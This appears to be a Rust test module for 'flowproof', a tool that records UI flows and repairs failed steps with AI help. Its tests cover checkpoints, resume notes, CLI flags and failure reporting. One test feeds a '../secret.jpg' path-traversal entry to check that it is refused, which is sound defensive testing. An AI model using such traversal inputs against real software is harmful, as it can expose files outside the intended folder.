    fn failure_after(steps: Vec<flowproof_trace::Step>) -> flowproof_agent::LocatedRecordError {
        flowproof_agent::LocatedRecordError {
            error: flowproof_agent::RecordError::ElementNotFound {
                intent: "Click reset".into(),
                selector: "id:reset-button".into(),
                hint: None,
            },
            at: Box::new(flowproof_agent::FailurePoint {
                step: Some(flowproof_agent::FailedStep {
                    number: 3,
                    id: "s0003".into(),
                    intent: "Click reset".into(),
                }),
                screen: None,
            }),
            completed: steps,
        }
    }

    /// A recording starts by clearing the last one's repair report, so a
    /// report is always about the latest recording, and one that quoted the
    /// screen does not stay beside a flow that has since recorded cleanly.
    #[test]
    fn a_new_recording_clears_the_last_ones_repair_report() {
        let dir = std::env::temp_dir().join("flowproof-stale-repair-report");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("temp dir");
        let out = dir.join("greet.trace.jsonl");
        let report = flowproof_agent::RepairReport {
            attempts: Vec::new(),
            outcome: flowproof_agent::RepairOutcome::Passed,
        };
        write_repair_report(&out, &report).expect("the report is written");
        assert!(dir.join("greet.repair.json").exists());
        // Another flow's report in the same folder is not this recording's to remove.
        let other = dir.join("other.repair.json");
        std::fs::write(&other, "{}").expect("another report");

        discard_repair_report(&out);
        assert!(!dir.join("greet.repair.json").exists());
        assert!(other.exists());
        // With nothing to remove it does nothing.
        discard_repair_report(&out);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn a_checkpoint_sits_beside_the_trace() {
        assert_eq!(
            checkpoint_path(Path::new("flows/greet.trace.jsonl")),
            Path::new("flows/greet.checkpoint.json")
        );
    }

    /// The round trip `--resume` depends on: a failure leaves its passed
    /// steps, resume prefers them to the trace, and a finished recording
    /// clears them.
    #[test]
    fn resume_prefers_the_checkpoint_and_a_finished_recording_clears_it() {
        let dir = std::env::temp_dir().join("flowproof-resume-checkpoint");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("temp dir");
        let out = dir.join("greet.trace.jsonl");
        let spec = FlowSpec::parse(
            "name: Greet\napp: web\nurl: https://example.test\nsteps:\n  - Press the greet button\n",
        )
        .expect("spec parses");
        assert!(resume_steps(&out).is_none(), "nothing to resume from");

        keep_checkpoint(
            &out,
            &spec,
            &failure_after(vec![
                checkpoint_step("s0001", "Type Ada into the name field"),
                checkpoint_step("s0002", "Press the greet button"),
            ]),
            None,
        );
        let (steps, from) = resume_steps(&out).expect("the checkpoint resumes");
        assert_eq!(from, "checkpoint");
        assert_eq!(steps.len(), 2);
        let saved: Checkpoint = serde_json::from_str(
            &std::fs::read_to_string(checkpoint_path(&out)).expect("the checkpoint was written"),
        )
        .expect("the checkpoint reads back");
        assert_eq!(saved.failed_at, Some(3));

        // Nothing passed this time: the old checkpoint is stale, not kept.
        keep_checkpoint(&out, &spec, &failure_after(Vec::new()), None);
        assert!(!checkpoint_path(&out).exists());

        keep_checkpoint(
            &out,
            &spec,
            &failure_after(vec![checkpoint_step("s0001", "x")]),
            None,
        );
        discard_checkpoint(&out);
        assert!(
            !checkpoint_path(&out).exists(),
            "a finished recording clears it"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn a_flow_that_scans_for_secret_leaks_keeps_no_checkpoint() {
        let dir = std::env::temp_dir().join("flowproof-resume-no-leak-checkpoint");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("temp dir");
        let out = dir.join("login.trace.jsonl");
        let spec = FlowSpec::parse(
            "name: Login\napp: web\nurl: https://example.test\nsteps:\n  - Sign in\n  \
             - assert_no_secret_leak: ${DB_PASSWORD}\n",
        )
        .expect("spec parses");
        keep_checkpoint(
            &out,
            &spec,
            &failure_after(vec![checkpoint_step("s0001", "Sign in")]),
            None,
        );
        assert!(
            !checkpoint_path(&out).exists(),
            "its trace waits for the leak scan, so a checkpoint must too"
        );
        // What is remembered about the stuck step quotes the same screens.
        let failure = failure_after(vec![checkpoint_step("s0001", "Sign in")]);
        let stuck = stuck_after(None, None, &failure, None);
        assert!(stuck.is_some());
        keep_checkpoint(&out, &spec, &failure, stuck);
        assert!(!checkpoint_path(&out).exists());
        std::fs::remove_dir_all(&dir).ok();
    }

    fn repair_attempt(
        intent: &str,
        rationale: &str,
        applied: bool,
    ) -> flowproof_agent::RepairAttempt {
        flowproof_agent::RepairAttempt {
            attempt: 1,
            category: "missing-target".into(),
            failing_intent: Some(intent.into()),
            error_detail: "no element matched id:reset-button".into(),
            rationale: Some(rationale.into()),
            applied,
        }
    }

    /// What a stuck step's history is made of: how the recording stopped,
    /// what repair answered, and on a later run the person's note, in the
    /// order they happened.
    #[test]
    fn a_stuck_step_remembers_what_was_tried_and_what_the_person_said() {
        let failure = failure_after(vec![checkpoint_step("s0001", "Sign in")]);
        let report = flowproof_agent::RepairReport {
            attempts: vec![
                repair_attempt("Click reset", "The button is named Clear.", true),
                repair_attempt("Click reset", "AI proposed no change", false),
                repair_attempt("Another step", "Not about this step.", true),
            ],
            outcome: flowproof_agent::RepairOutcome::BudgetExhausted {
                last_error: "x".into(),
            },
        };
        let first = stuck_after(None, None, &failure, Some(&report)).expect("failed at a step");
        assert_eq!(first.intent, "Click reset");
        let texts: Vec<&str> = first.history.iter().map(|t| t.text.as_str()).collect();
        assert_eq!(
            texts,
            [
                "Stopped at this step: no element matched id:reset-button",
                "Changed the step and ran the flow again, and it stopped again: The button is named Clear.",
                "AI proposed no change. Ran the flow again without changing it, and it stopped again.",
            ]
        );
        let kinds: Vec<TurnKind> = first.history.iter().map(|t| t.kind).collect();
        assert_eq!(kinds, [TurnKind::Stopped, TurnKind::Tried, TurnKind::Tried]);

        // The next run was given a note and stopped at the same step.
        let second = stuck_after(
            Some(&first),
            Some("It is in the More menu."),
            &failure,
            None,
        )
        .expect("failed at a step");
        assert_eq!(second.history.len(), 5);
        assert_eq!(second.history[3].kind, TurnKind::Said);
        assert_eq!(second.history[4].kind, TurnKind::Stopped);
        assert_eq!(second.history[3].text, "It is in the More menu.");
        assert!(second.history[4].text.starts_with("Stopped at this step: "));

        // The model hears the person's earlier words as theirs.
        let guidance = second.guidance(Some("Open More first."));
        assert_eq!(guidance.intent, "Click reset");
        assert_eq!(
            guidance.earlier[3],
            "The person recording said: \"It is in the More menu.\""
        );
        assert_eq!(guidance.note.as_deref(), Some("Open More first."));
    }

    #[test]
    fn a_recording_that_stops_at_another_step_starts_its_history_again() {
        let earlier = Stuck {
            intent: "Sign in".into(),
            history: vec![Turn::new(
                TurnKind::Stopped,
                "Stopped at this step: no Sign in button",
            )],
        };
        let failure = failure_after(Vec::new());
        let stuck = stuck_after(Some(&earlier), Some("a note about Sign in"), &failure, None)
            .expect("failed at a step");
        assert_eq!(stuck.intent, "Click reset");
        assert_eq!(
            stuck.history.len(),
            1,
            "neither the old history nor its note"
        );
        assert_eq!(stuck.history[0].kind, TurnKind::Stopped);
    }

    #[test]
    fn a_failure_that_is_not_at_a_step_remembers_nothing() {
        let mut failure = failure_after(Vec::new());
        failure.at.step = None;
        assert!(stuck_after(None, None, &failure, None).is_none());
    }

    #[test]
    fn a_turn_is_one_bounded_line() {
        let turn = Turn::new(
            TurnKind::Tried,
            &format!("first line\n  second {}", "x".repeat(900)),
        );
        assert!(turn.text.starts_with("first line second xxx"));
        assert_eq!(turn.text.chars().count(), MAX_TURN_CHARS + 1);
        assert!(turn.text.ends_with('…'));
        let long = Stuck {
            intent: "Click reset".into(),
            history: (0..40)
                .map(|n| Turn::new(TurnKind::Tried, &format!("turn {n}")))
                .collect(),
        };
        let kept = stuck_after(Some(&long), None, &failure_after(Vec::new()), None)
            .expect("failed at a step");
        assert_eq!(kept.history.len(), MAX_TURNS);
        assert_eq!(kept.history[0].text, "turn 17");
    }

    /// The stuck step outlives the process in the checkpoint: kept even when
    /// no step passed, read back by the next `--resume`, and absent from a
    /// checkpoint written before it existed.
    #[test]
    fn the_checkpoint_keeps_the_stuck_step_for_the_next_resume() {
        let dir = std::env::temp_dir().join("flowproof-resume-stuck-step");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("temp dir");
        let out = dir.join("greet.trace.jsonl");
        let spec = FlowSpec::parse(
            "name: Greet\napp: web\nurl: https://example.test\nsteps:\n  - Click reset\n",
        )
        .expect("spec parses");
        assert!(stuck_step(&out).is_none(), "no checkpoint yet");

        let failure = failure_after(Vec::new());
        keep_checkpoint(
            &out,
            &spec,
            &failure,
            stuck_after(None, None, &failure, None),
        );
        let stuck = stuck_step(&out).expect("kept though no step passed");
        assert_eq!(stuck.intent, "Click reset");
        assert!(
            resume_steps(&out).is_none(),
            "but there are no steps to replay"
        );

        std::fs::write(checkpoint_path(&out), r#"{"failed_at":2,"steps":[]}"#)
            .expect("an older checkpoint");
        assert!(stuck_step(&out).is_none());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn a_note_needs_resume_and_something_to_say() {
        let record = |extra: &[&str]| {
            let mut args = vec!["flowproof", "record", "insurance.flow.yaml"];
            args.extend_from_slice(extra);
            Cli::try_parse_from(args)
        };
        assert!(matches!(
            record(&["--resume", "--note", "  the green banner  "])
                .expect("parses")
                .command,
            Command::Record { note: Some(note), .. } if note == "the green banner"
        ));
        assert!(
            record(&["--note", "the green banner"]).is_err(),
            "a note is about a recording that is being resumed"
        );
        assert!(record(&["--resume", "--note", "   "]).is_err());
        let long = "x".repeat(MAX_NOTE_CHARS + 1);
        assert!(record(&["--resume", "--note", long.as_str()]).is_err());
    }

    #[test]
    fn author_from_video_checks_alone_but_drafts_only_with_app_name_and_out() {
        assert!(
            Cli::try_parse_from(["flowproof", "author-from-video", "demo.mp4", "--check"]).is_ok()
        );
        assert!(Cli::try_parse_from(["flowproof", "author-from-video", "demo.mp4"]).is_err());
        assert!(Cli::try_parse_from([
            "flowproof",
            "author-from-video",
            "demo.mp4",
            "--app",
            "web",
            "--name",
            "Order",
            "--out",
            "order.flow.yaml",
            "--url",
            "https://shop.example.test/",
        ])
        .is_ok());
    }

    #[test]
    fn author_from_video_writes_frames_alone_and_never_with_check() {
        let frames = |extra: &[&str]| {
            let mut args = vec![
                "flowproof",
                "author-from-video",
                "demo.mp4",
                "--frames-out",
                "f",
            ];
            args.extend_from_slice(extra);
            Cli::try_parse_from(args)
        };
        assert!(frames(&[]).is_ok());
        assert!(frames(&["--json"]).is_ok());
        assert!(frames(&["--check"]).is_err());
    }

    #[test]
    fn frames_dir_drafts_without_a_video_and_never_with_one() {
        let draft = ["--app", "web", "--name", "N", "--out", "n.flow.yaml"];
        let mut args = vec!["flowproof", "author-from-video", "--frames-dir", "f"];
        args.extend_from_slice(&draft);
        assert!(Cli::try_parse_from(&args).is_ok());
        args.push("demo.mp4");
        assert!(Cli::try_parse_from(&args).is_err());
        assert!(Cli::try_parse_from([
            "flowproof",
            "author-from-video",
            "--frames-dir",
            "f",
            "--check"
        ])
        .is_err());
    }

    #[test]
    fn frames_dir_reads_only_files_inside_its_folder() {
        let dir = std::env::temp_dir().join(format!("flowproof-frames-dir-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("dir");
        std::fs::write(
            dir.join("manifest.json"),
            r#"{"duration_ms": 1000, "frames": [{"file": "../secret.jpg", "at_ms": 0}]}"#,
        )
        .expect("manifest");
        let err = cmd_author_from_frames_dir(
            &dir,
            Some("web".into()),
            Some("n".into()),
            None,
            Some(dir.join("n.flow.yaml")),
            false,
        )
        .expect_err("refused");
        assert!(err.contains("not a file in that folder"), "{err}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn frames_out_refuses_a_folder_that_already_holds_files() {
        let dir = std::env::temp_dir().join(format!("flowproof-frames-out-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("dir");
        std::fs::write(dir.join("001.jpg"), b"old").expect("file");
        let err = cmd_video_frames_out(Path::new("missing.mp4"), &dir, false).expect_err("refused");
        assert!(err.contains("not empty"), "{err}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn resume_and_reuse_do_not_combine() {
        assert!(Cli::try_parse_from(["flowproof", "record", "a.flow.yaml", "--resume"]).is_ok());
        assert!(
            Cli::try_parse_from(["flowproof", "record", "a.flow.yaml", "--resume", "--reuse"])
                .is_err()
        );
    }

    #[test]
    fn the_repair_prompt_names_each_passed_flow_step_once() {
        let step = |intent: &str| -> flowproof_trace::Step {
            serde_json::from_value(serde_json::json!({
                "id": "s0001",
                "intent": intent,
                "action": {"type": "click", "params": {}},
                "selectors": [],
                "sync": {"pre": [], "post": []},
                "artifacts": {},
            }))
            .expect("a minimal step")
        };
        assert_eq!(
            passed_intents(&[
                step("Fill in the email and continue"),
                step("Fill in the email and continue"),
                step("Save the profile"),
            ]),
            ["Fill in the email and continue", "Save the profile"]
        );
        assert!(passed_intents(&[]).is_empty());
    }

    #[test]
    fn keep_open_is_explicit_on_record_and_run() {
        let record =
            Cli::try_parse_from(["flowproof", "record", "insurance.flow.yaml", "--keep-open"])
                .expect("record flag parses");
        assert!(matches!(
            record.command,
            Command::Record {
                keep_open: true,
                ..
            }
        ));

        let run = Cli::try_parse_from(["flowproof", "run", "insurance.flow.yaml", "--keep-open"])
            .expect("run flag parses");
        assert!(matches!(
            run.command,
            Command::Run {
                keep_open: true,
                ..
            }
        ));

        let default = Cli::try_parse_from(["flowproof", "record", "insurance.flow.yaml"])
            .expect("default parses");
        assert!(matches!(
            default.command,
            Command::Record {
                keep_open: false,
                ..
            }
        ));

        assert!(
            Cli::try_parse_from([
                "flowproof",
                "record",
                "insurance.flow.yaml",
                "--keep-open",
                "--json",
            ])
            .is_err(),
            "interactive waiting and machine-readable output must not mix"
        );
    }

    #[test]
    fn repair_attempts_is_bounded_and_excludes_no_repair() {
        let record = |extra: &[&str]| {
            let mut args = vec!["flowproof", "record", "insurance.flow.yaml"];
            args.extend_from_slice(extra);
            Cli::try_parse_from(args)
        };
        assert!(matches!(
            record(&["--repair-attempts", "5"])
                .expect("in range")
                .command,
            Command::Record {
                repair_attempts: Some(5),
                ..
            }
        ));
        assert!(matches!(
            record(&[]).expect("default parses").command,
            Command::Record {
                repair_attempts: None,
                ..
            }
        ));
        for out_of_range in ["0", "11"] {
            assert!(
                record(&["--repair-attempts", out_of_range]).is_err(),
                "{out_of_range} is outside 1-10"
            );
        }
        assert!(
            record(&["--repair-attempts", "2", "--no-repair"]).is_err(),
            "a budget for a loop that is switched off is a contradiction"
        );
    }

    #[test]
    fn an_unset_repair_budget_keeps_the_default_of_three() {
        assert_eq!(RepairBudget::new(None).max_attempts, 3);
        assert_eq!(
            RepairBudget::new(Some(7)),
            RepairBudget {
                max_attempts: 7,
                used: 0
            }
        );
    }

    #[test]
    fn keep_open_rejects_suites_and_retries_before_execution() {
        let dir = std::env::temp_dir().join("flowproof-keep-open-suite-test");
        std::fs::create_dir_all(&dir).expect("temp directory");
        assert_eq!(
            run_cli(["run", &dir.to_string_lossy(), "--keep-open"]),
            EXIT_ERROR,
            "a suite must not pause once per flow"
        );
        std::fs::remove_dir_all(&dir).ok();

        assert_eq!(
            run_cli([
                "run",
                "insurance.flow.yaml",
                "--keep-open",
                "--retries",
                "1",
            ]),
            EXIT_ERROR,
            "inspection is one final attempt, not every retry"
        );
    }

    #[test]
    fn record_defaults_headed_run_defaults_headless() {
        const KEY: &str = "FLOWPROOF_HEADED";
        let restore = std::env::var_os(KEY);
        std::env::remove_var(KEY);

        assert!(
            resolve_headed(false, false, true),
            "record's default is headed"
        );
        assert!(
            !resolve_headed(false, false, false),
            "run's default stays headless"
        );

        match restore {
            Some(value) => std::env::set_var(KEY, value),
            None => std::env::remove_var(KEY),
        }
    }

    /// Keeping a browser and showing it are separate: `--leave-open` and
    /// `--attach` take `--headless`, which used to be refused.
    #[test]
    fn a_kept_browser_can_be_headless() {
        for kept in ["--leave-open", "--attach"] {
            for visibility in ["--headless", "--headed"] {
                assert!(
                    Cli::try_parse_from([
                        "flowproof",
                        "run",
                        "shop.flow.yaml",
                        kept,
                        "shop.session.json",
                        visibility,
                    ])
                    .is_ok(),
                    "{kept} must accept {visibility}"
                );
            }
        }
    }

    /// With no flag a kept browser is shown, as it always was; `--headless`
    /// hides it.
    #[test]
    fn a_kept_browser_is_shown_unless_headless_is_asked_for() {
        // Neither answer depends on an ambient FLOWPROOF_HEADED, so this
        // leaves the environment alone.
        let kept = true;
        assert!(
            resolve_headed(false, false, kept),
            "a kept browser's default is shown"
        );
        assert!(
            !resolve_headed(false, true, kept),
            "--headless must hide a kept browser"
        );
    }

    #[test]
    fn explicit_flag_overrides_ambient_env_and_default() {
        const KEY: &str = "FLOWPROOF_HEADED";
        let restore = std::env::var_os(KEY);
        std::env::set_var(KEY, "1");

        assert!(
            !resolve_headed(false, true, true),
            "--headless must win over an ambient FLOWPROOF_HEADED and a headed default"
        );
        assert!(
            resolve_headed(true, false, false),
            "--headed must win even against run's headless default"
        );

        match restore {
            Some(value) => std::env::set_var(KEY, value),
            None => std::env::remove_var(KEY),
        }
    }

    #[test]
    fn headed_and_headless_flags_are_mutually_exclusive() {
        assert!(
            Cli::try_parse_from([
                "flowproof",
                "record",
                "insurance.flow.yaml",
                "--headed",
                "--headless",
            ])
            .is_err(),
            "record must reject contradictory visibility flags"
        );
        assert!(
            Cli::try_parse_from([
                "flowproof",
                "run",
                "insurance.flow.yaml",
                "--headed",
                "--headless",
            ])
            .is_err(),
            "run must reject contradictory visibility flags"
        );
    }

    #[test]
    fn headless_conflicts_with_keep_open() {
        assert!(
            Cli::try_parse_from([
                "flowproof",
                "run",
                "insurance.flow.yaml",
                "--headless",
                "--keep-open",
            ])
            .is_err(),
            "keep-open implies a visible browser, so --headless contradicts it"
        );
    }

    /// `--agent`, `--sap`, `--fiori`, and `--ai` are mutually exclusive on
    /// `doctor`, enforced by clap before any handler runs.
    #[test]
    fn doctor_agent_conflicts_with_sap() {
        assert!(
            Cli::try_parse_from(["flowproof", "doctor", "--agent", "./start-agent", "--sap"])
                .is_err(),
            "--agent and --sap answer different questions and must not combine"
        );
    }

    #[test]
    fn doctor_agent_conflicts_with_fiori() {
        assert!(Cli::try_parse_from([
            "flowproof",
            "doctor",
            "--agent",
            "./start-agent",
            "--fiori"
        ])
        .is_err());
    }

    #[test]
    fn doctor_sap_conflicts_with_fiori() {
        assert!(Cli::try_parse_from(["flowproof", "doctor", "--sap", "--fiori"]).is_err());
    }

    #[test]
    fn doctor_ai_conflicts_with_the_other_modes() {
        assert!(Cli::try_parse_from(["flowproof", "doctor", "--ai", "--sap"]).is_err());
        assert!(Cli::try_parse_from(["flowproof", "doctor", "--ai", "--fiori"]).is_err());
        assert!(
            Cli::try_parse_from(["flowproof", "doctor", "--ai", "--agent", "./start-agent"])
                .is_err()
        );
    }

    /// The documented onboarding invocation
    /// (`docs/agent-testing.md:139`) must keep parsing exactly as it always
    /// has - `--agent` moved from required to optional to make room for
    /// `--sap`/`--fiori`, and that move must not disturb this.
    #[test]
    fn doctor_agent_alone_still_parses() {
        assert!(Cli::try_parse_from(["flowproof", "doctor", "--agent", "./start-agent"]).is_ok());
    }

    #[test]
    fn doctor_sap_alone_parses() {
        assert!(Cli::try_parse_from(["flowproof", "doctor", "--sap"]).is_ok());
    }

    #[test]
    fn doctor_fiori_alone_parses() {
        assert!(Cli::try_parse_from(["flowproof", "doctor", "--fiori"]).is_ok());
    }

    #[test]
    fn doctor_ai_alone_parses() {
        assert!(Cli::try_parse_from(["flowproof", "doctor", "--ai"]).is_ok());
    }

    /// clap accepts `doctor` with none of the four - that's deliberate
    /// (there is no natural default among them), so the "pick one" error is
    /// `run_cli`'s job, not clap's. Covered separately below.
    #[test]
    fn doctor_with_none_of_the_four_parses_but_run_cli_rejects_it() {
        assert!(Cli::try_parse_from(["flowproof", "doctor"]).is_ok());
        assert_eq!(
            run_cli(["doctor"]),
            EXIT_ERROR,
            "run_cli must name the missing choice rather than panic or silently no-op"
        );
    }

    #[test]
    fn headed_mode_environment_is_scoped_to_the_command() {
        const KEY: &str = "FLOWPROOF_HEADED";
        let restore = std::env::var_os(KEY);

        std::env::remove_var(KEY);
        let visible_inside = with_headed_mode(true, || std::env::var_os(KEY).is_some());
        assert!(visible_inside, "the adapter sees the scoped flag");
        assert!(
            std::env::var_os(KEY).is_none(),
            "the flag is restored after"
        );

        std::env::set_var(KEY, "1");
        let hidden_inside = with_headed_mode(false, || std::env::var_os(KEY).is_some());
        assert!(
            !hidden_inside,
            "an explicit headless resolution must force-remove an ambient flag"
        );
        assert_eq!(
            std::env::var_os(KEY).as_deref(),
            Some(std::ffi::OsStr::new("1")),
            "the prior ambient value is restored after"
        );

        match restore {
            Some(value) => std::env::set_var(KEY, value),
            None => std::env::remove_var(KEY),
        }
    }

    #[test]
    fn keep_open_environment_is_scoped_to_the_command() {
        const KEY: &str = "FLOWPROOF_KEEP_BROWSER_OPEN";
        let restore = std::env::var_os(KEY);
        std::env::remove_var(KEY);
        let visible_inside = with_keep_browser_open(true, || std::env::var_os(KEY).is_some());
        assert!(visible_inside, "the adapter sees the scoped flag");
        assert!(
            std::env::var_os(KEY).is_none(),
            "the flag is restored after"
        );
        if let Some(value) = restore {
            std::env::set_var(KEY, value);
        }
    }

    #[test]
    fn cli_accepts_opt_in_video_with_low_detail() {
        let cli = Cli::try_parse_from([
            "flowproof",
            "run",
            "demo.flow.yaml",
            "--recording-detail",
            "low",
            "--video",
            "--highlight-cursor",
        ])
        .expect("recording controls parse");
        match cli.command {
            Command::Run {
                recording_detail,
                video,
                highlight_cursor,
                ..
            } => {
                assert_eq!(recording_detail, RecordingDetailArg::Low);
                assert!(video);
                assert!(highlight_cursor);
            }
            _ => panic!("expected run command"),
        }

        let default = Cli::try_parse_from(["flowproof", "run", "demo.flow.yaml"])
            .expect("default recording controls parse");
        assert!(matches!(default.command, Command::Run { video: false, .. }));
    }

    #[test]
    fn parse_env_lines_is_dotenv_ish_and_strict() {
        let pairs = parse_env_lines(
            "# minted by datamaker\nMATERIAL=100-100\n\nNET_PRICE=123.45\n  PLANT=1010\n",
        )
        .expect("well-formed output parses");
        assert_eq!(
            pairs,
            vec![
                ("MATERIAL".to_string(), "100-100".to_string()),
                ("NET_PRICE".to_string(), "123.45".to_string()),
                ("PLANT".to_string(), "1010".to_string()),
            ]
        );
        // Values are verbatim — an equals sign inside the value survives.
        let pairs = parse_env_lines("QUERY=a=b\n").expect("parses");
        assert_eq!(pairs[0].1, "a=b");

        let err = parse_env_lines("MATERIAL=1\nnot key value\n").expect_err("malformed fails");
        assert!(err.contains("line 2"), "names the line: {err}");
        let err = parse_env_lines("2BAD=x\n").expect_err("bad name fails");
        assert!(err.contains("invalid name"), "{err}");
    }

    #[test]
    fn record_failure_json_keeps_the_clarification_payload() {
        let c = flowproof_agent::Clarification {
            step: "make required field changes".into(),
            step_index: 3,
            stage: flowproof_agent::ClarifyStage::NoModel,
            reason: "no model backend".into(),
            capture_reference: None,
            capture_candidates: vec![],
            rules_error: Some("no rule matches".into()),
            completed_steps: vec![],
            scene: vec![],
            hint: flowproof_agent::Clarification::HINT.into(),
        };
        let err = flowproof_agent::RecordError::NeedsClarification(Box::new(c)).into();
        let payload = record_failure_json(&err);
        assert_eq!(
            payload["needs_clarification"]["step"],
            "make required field changes"
        );
        assert_eq!(payload["needs_clarification"]["stage"], "no_model");
        assert_eq!(payload["failure"]["kind"], "needs_clarification");

        // Every other failure is structured too, never a bare stderr line.
        let other = flowproof_agent::RecordError::UnknownApp("oracle".into()).into();
        let payload = record_failure_json(&other);
        assert_eq!(payload["failure"]["kind"], "flow_setup");
        assert!(payload["error"]
            .as_str()
            .expect("error is a string")
            .contains("oracle"));
        assert!(payload.get("needs_clarification").is_none());
    }

    /// A missing browser reaches the CLI as a message, wrapped by whatever
    /// built the driver; it must still come out as its own kind, with the
    /// two ways to fix it, and every other setup failure must not.
    #[test]
    fn a_missing_browser_is_its_own_setup_failure() {
        let missing = flowproof_adapters::AdapterError::NoBrowser("none installed".into());
        let payload = setup_failure_json(&format!("opening the browser: {missing}"));
        assert_eq!(payload["failure"]["kind"], "no_browser");
        let hint = payload["failure"]["hint"]
            .as_str()
            .expect("hint is a string");
        assert!(
            hint.contains("Install") && hint.contains("CHROME"),
            "{hint}"
        );

        let other = setup_failure_json("spec has no url");
        assert_eq!(other["failure"]["kind"], "flow_setup");
    }

    /// The hint for a refused key points at the key, never at the step.
    #[test]
    fn a_refused_key_reports_model_auth_with_a_key_hint() {
        let err =
            flowproof_agent::RecordError::Agent(flowproof_agent::AgentError::ModelRefusedKey {
                provider: "Anthropic".into(),
                status: 401,
                detail: ": invalid x-api-key".into(),
            })
            .into();
        let payload = record_failure_json(&err);
        assert_eq!(payload["failure"]["kind"], "model_auth");
        let hint = payload["failure"]["hint"]
            .as_str()
            .expect("hint is a string");
        assert!(hint.contains("flowproof config ai"), "{hint}");
        assert!(!hint.contains("Name the field"), "{hint}");
    }

    #[test]
    fn a_step_sap_refused_reports_sap_s_own_message() {
        let err = flowproof_agent::LocatedRecordError {
            error: flowproof_agent::RecordError::ElementNotFound {
                intent: "Enter the material".into(),
                selector: "id:wnd[0]/usr/ctxtRMMG1-MATNR".into(),
                hint: None,
            },
            completed: Vec::new(),
            at: Box::new(flowproof_agent::FailurePoint {
                step: Some(flowproof_agent::FailedStep {
                    number: 4,
                    id: "s0004".into(),
                    intent: "Enter the material".into(),
                }),
                screen: Some(flowproof_driver::FailureScreen {
                    title: Some("Create Material (Initial Screen)".into()),
                    transaction: Some("MM01".into()),
                    status: Some(flowproof_driver::StatusMessage {
                        severity: "error".into(),
                        text: "Material TEST-1 does not exist".into(),
                    }),
                    ..Default::default()
                }),
            }),
        };
        let payload = record_failure_json(&err);
        let failure = &payload["failure"];
        assert_eq!(failure["kind"], "rejected_by_app");
        assert_eq!(failure["step"]["id"], "s0004");
        assert_eq!(failure["screen"]["transaction"], "MM01");
        assert_eq!(
            failure["screen"]["status"]["text"],
            "Material TEST-1 does not exist"
        );
        assert!(failure["hint"]
            .as_str()
            .expect("hint is a string")
            .contains("Material TEST-1 does not exist"));
    }

    #[test]
    fn a_missing_field_names_the_screen_or_the_popup_over_it() {
        let screen = flowproof_driver::FailureScreen {
            title: Some("Create Sales Order".into()),
            transaction: Some("VA01".into()),
            ..Default::default()
        };
        let hint = failure_hint("element_not_found", Some(&screen));
        assert!(hint.contains("\"Create Sales Order\" (VA01)"), "{hint}");

        let covered = flowproof_driver::FailureScreen {
            popup: Some(flowproof_driver::PopupText {
                title: "Information".into(),
                text: "Pricing date is in the past".into(),
            }),
            ..screen
        };
        let hint = failure_hint("element_not_found", Some(&covered));
        assert!(hint.contains("\"Information\""), "{hint}");
        // A warning on the status bar is not a refusal.
        assert_eq!(
            failure_kind("element_not_found", Some(&covered)),
            "element_not_found"
        );
    }

    #[test]
    fn order_specs_honors_the_manifest_then_falls_back_to_sorted() {
        let dir = Path::new("/suite");
        let mut specs = vec![
            PathBuf::from("/suite/z/last.flow.yaml"),
            PathBuf::from("/suite/a/unlisted.flow.yaml"),
            PathBuf::from("/suite/smoke/login.flow.yaml"),
        ];
        order_specs(
            &mut specs,
            dir,
            &[
                "smoke/login.flow.yaml".to_string(),
                "z/last.flow.yaml".to_string(),
            ],
        );
        assert_eq!(
            specs,
            vec![
                PathBuf::from("/suite/smoke/login.flow.yaml"), // listed 1st
                PathBuf::from("/suite/z/last.flow.yaml"),      // listed 2nd
                PathBuf::from("/suite/a/unlisted.flow.yaml"),  // unlisted, sorted after
            ]
        );
    }

    #[test]
    fn order_specs_is_a_noop_without_an_order() {
        let mut specs = vec![
            PathBuf::from("/s/b.flow.yaml"),
            PathBuf::from("/s/a.flow.yaml"),
        ];
        let before = specs.clone();
        order_specs(&mut specs, Path::new("/s"), &[]);
        assert_eq!(specs, before);
    }

    #[test]
    fn default_trace_path_strips_flow_suffix() {
        assert_eq!(
            default_trace_path(Path::new("flows/calc.flow.yaml")),
            PathBuf::from("flows/calc.trace.jsonl")
        );
        assert_eq!(
            default_trace_path(Path::new("other.yaml")),
            PathBuf::from("other.trace.jsonl")
        );
    }

    #[test]
    fn missing_trace_is_a_clean_error() {
        let code = run_cli(["run", "/nonexistent/calc.flow.yaml"]);
        assert_eq!(code, EXIT_ERROR);
    }

    #[test]
    fn help_exits_zero() {
        assert_eq!(run_cli(["--help"]), EXIT_PASS);
    }
}
